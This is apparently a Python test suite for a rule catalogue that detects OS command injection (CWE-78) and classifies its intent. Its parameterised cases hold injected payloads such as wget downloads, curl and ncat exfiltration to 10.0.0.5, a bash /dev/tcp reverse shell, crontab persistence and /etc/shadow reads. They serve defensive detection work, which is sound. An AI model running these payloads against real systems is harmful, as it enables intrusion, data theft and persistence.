"""Pruebas del catálogo v0 de CWE-78 (criterio C3 de docs/sprint-1/cierre.md).

Comprueban el comportamiento determinista de las reglas del catálogo
incluido: positivos por intención, cobertura individual de cada regla,
negativos (benignos, ataques sin intención reconocible y menciones,
ayuda o versión), empates por prioridad, confianza heurística y
trazabilidad de cada regla a su fuente. No son una evaluación del
catálogo: eso corresponde al conjunto de datos del Sprint 2.
"""

import json
import re
from importlib.resources import files

import pytest

from contrato.modelos import INTENCION_DESCONOCIDA, Peticion
from cwe78.motor import Catalogo, analizar

DATOS = json.loads(
    files("cwe78").joinpath("catalogo.json").read_text(encoding="utf-8")
)
REGLAS = DATOS["_reglas"]
TECNICAS = DATOS["_fuentes"]["tecnicas"]


def _analizar(valor: str, catalogo: Catalogo):
    return analizar(
        Peticion(origen="anon", ruta="/diagnostico/ping", parametro="host", valor=valor),
        catalogo,
        complemento="cwe78",
    )


# Trazabilidad: ninguna regla sin fuente, ninguna fuente sin regla


def test_cada_expresion_del_catalogo_tiene_su_regla_trazada():
    trazadas = {(r["intencion"], r["expresion"]) for r in REGLAS}
    en_catalogo = {
        (intencion, expresion)
        for intencion, expresiones in DATOS["palabras_clave"].items()
        for expresion in expresiones
    }
    assert en_catalogo == trazadas
    assert len(REGLAS) == len(trazadas), "hay reglas repetidas"


def test_cada_regla_cita_una_tecnica_declarada_y_cada_tecnica_se_usa():
    usadas = {r["tecnica"] for r in REGLAS}
    assert usadas <= set(TECNICAS)
    assert set(TECNICAS) <= usadas, "hay técnicas declaradas sin regla"
    for tecnica, datos in TECNICAS.items():
        assert datos["url"].startswith("https://attack.mitre.org/versions/v20/techniques/")
        assert datos["nombre"] and datos["tactica"]


def test_las_fuentes_estan_versionadas():
    attack = DATOS["_fuentes"]["attack"]
    commix = DATOS["_fuentes"]["commix"]
    assert attack["version"] == "v20.1"
    assert "ATT%26CK-v20.1" in attack["datos"]
    assert re.fullmatch(r"[0-9a-f]{40}", commix["revision"])
    assert commix["revision"] in commix["url"]


def test_identificadores_unicos_y_cinco_intenciones_cubiertas(catalogo_real):
    assert len({r["id"] for r in REGLAS}) == len(REGLAS)
    assert {r["intencion"] for r in REGLAS} == set(catalogo_real.prioridad)


def test_la_prioridad_documentada_no_cambia(catalogo_real):
    assert catalogo_real.prioridad == (
        "persistencia",
        "exfiltracion",
        "movimiento_lateral",
        "descarga_herramientas",
        "reconocimiento",
    )


# Cobertura individual de las reglas


@pytest.mark.parametrize("regla", REGLAS, ids=[r["id"] for r in REGLAS])
def test_cada_regla_reconoce_su_ejemplo(regla, catalogo_real):
    v = _analizar(regla["ejemplo"], catalogo_real)

    assert v.es_ataque is True
    assert v.intencion == regla["intencion"]
    patron = re.compile(regla["expresion"], re.IGNORECASE)
    assert any(patron.search(s) for s in v.evidencia["segmentos"])


# Positivos por intención (además de los ejemplos de cada regla)


@pytest.mark.parametrize(
    ("valor", "intencion"),
    [
        ("127.0.0.1&&id", "reconocimiento"),
        ("127.0.0.1$(whoami)", "reconocimiento"),
        ("127.0.0.1;sudo /usr/bin/uname -r", "reconocimiento"),
        ("127.0.0.1%3Bcat%20/etc/group", "reconocimiento"),
        ("127.0.0.1;/usr/bin/wget -q http://10.0.0.5/t", "descarga_herramientas"),
        ("127.0.0.1;rsync u@10.0.0.5:/t /tmp/t", "descarga_herramientas"),
        ("127.0.0.1;echo '* * * * * /tmp/t' | crontab -", "persistencia"),
        ("127.0.0.1;adduser eve", "persistencia"),
        ("127.0.0.1;curl --data-binary @/tmp/d http://10.0.0.5/", "exfiltracion"),
        ("127.0.0.1;ncat 10.0.0.5 9 < /tmp/d", "exfiltracion"),
        ("127.0.0.1;ssh u@10.0.0.7 id", "movimiento_lateral"),
        ("127.0.0.1;sudo sshpass -p x ssh u@10.0.0.7", "movimiento_lateral"),
        # -v (detallado) no es -V (versión): la exclusión distingue mayúsculas
        ("127.0.0.1;curl -v -o /tmp/t http://10.0.0.5/t", "descarga_herramientas"),
        ("127.0.0.1;wget -v http://10.0.0.5/t", "descarga_herramientas"),
        ("127.0.0.1;ssh -v u@10.0.0.7", "movimiento_lateral"),
        ("127.0.0.1;ls -v", "reconocimiento"),
    ],
)
def test_positivos_por_intencion(valor, intencion, catalogo_real):
    v = _analizar(valor, catalogo_real)

    assert v.es_ataque is True
    assert v.intencion == intencion


# Negativos


@pytest.mark.parametrize("valor", ["127.0.0.1", "example.com", "8.8.8.8"])
def test_benignos_no_son_ataque(valor, catalogo_real):
    v = _analizar(valor, catalogo_real)

    assert v.es_ataque is False
    assert v.intencion == INTENCION_DESCONOCIDA


@pytest.mark.parametrize(
    "valor",
    [
        # Ataques sin intención reconocible
        "127.0.0.1;sleep 5",
        "127.0.0.1;echo hola",
        "127.0.0.1;touch /tmp/marcador",
        # Fuera de las cinco intenciones (huecos declarados en el README)
        "127.0.0.1;bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
        "127.0.0.1;cat /etc/shadow",
        # Menciones textuales: no ejecutan la orden
        "127.0.0.1;echo id",
        "127.0.0.1;echo hostname",
        "127.0.0.1;echo sshpass",
        "127.0.0.1;echo /etc/passwd",
        "127.0.0.1;echo wget curl useradd",
        # Ayuda, versión o lectura
        "127.0.0.1;curl --version",
        "127.0.0.1;curl -V",
        "127.0.0.1;wget -V",
        "127.0.0.1;crontab --help",
        "127.0.0.1;crontab -l",
        "127.0.0.1;useradd --help",
        "127.0.0.1;uname --version",
        "127.0.0.1;ssh -V",
        "127.0.0.1;whoami --help",
        "127.0.0.1;whoami --version",
        "127.0.0.1;ifconfig --help",
        "127.0.0.1;netstat --version",
        "127.0.0.1;sshpass -V",
        "127.0.0.1;cat --help /etc/passwd",
        "127.0.0.1;scp --help",
        "127.0.0.1;getent passwd --help",
        "127.0.0.1;ss -V",
        # Formas que la regla exige y que aquí faltan
        "127.0.0.1;ssh 10.0.0.7",
        "127.0.0.1;ssh-keygen -t ed25519",
        '127.0.0.1;bash -c "id"',
    ],
)
def test_ataques_sin_intencion_reconocible_son_desconocida(valor, catalogo_real):
    v = _analizar(valor, catalogo_real)

    assert v.es_ataque is True
    assert v.intencion == INTENCION_DESCONOCIDA
    assert v.confianza == 0.0


# Empates: se resuelven por la prioridad documentada


@pytest.mark.parametrize(
    ("valor", "intencion", "confianza"),
    [
        ("127.0.0.1;whoami;crontab /tmp/c", "persistencia", 0.5),
        ("127.0.0.1;id;wget http://10.0.0.5/t", "descarga_herramientas", 0.5),
        ("127.0.0.1;curl -d @/tmp/d http://10.0.0.5/", "exfiltracion", 0.5),
        ("127.0.0.1;scp /tmp/d u@10.0.0.5:/tmp", "exfiltracion", 0.5),
        ("127.0.0.1;id;wget http://10.0.0.5/t;useradd eve", "persistencia", 0.333),
    ],
)
def test_empates_por_prioridad(valor, intencion, confianza, catalogo_real):
    v = _analizar(valor, catalogo_real)

    assert v.intencion == intencion
    assert v.confianza == confianza


# Confianza: proporción heurística, no probabilidad calibrada


def test_una_sola_coincidencia_da_confianza_uno(catalogo_real):
    v = _analizar("127.0.0.1;whoami", catalogo_real)

    assert v.intencion == "reconocimiento"
    assert v.confianza == 1.0


def test_una_expresion_cuenta_una_vez_por_segmento(catalogo_real):
    # Dos segmentos con whoami: dos coincidencias de la misma regla.
    v = _analizar("127.0.0.1;whoami;whoami", catalogo_real)

    assert v.evidencia["coincidencias"] == [
        "reconocimiento:whoami",
        "reconocimiento:whoami",
    ]
    assert v.confianza == 1.0
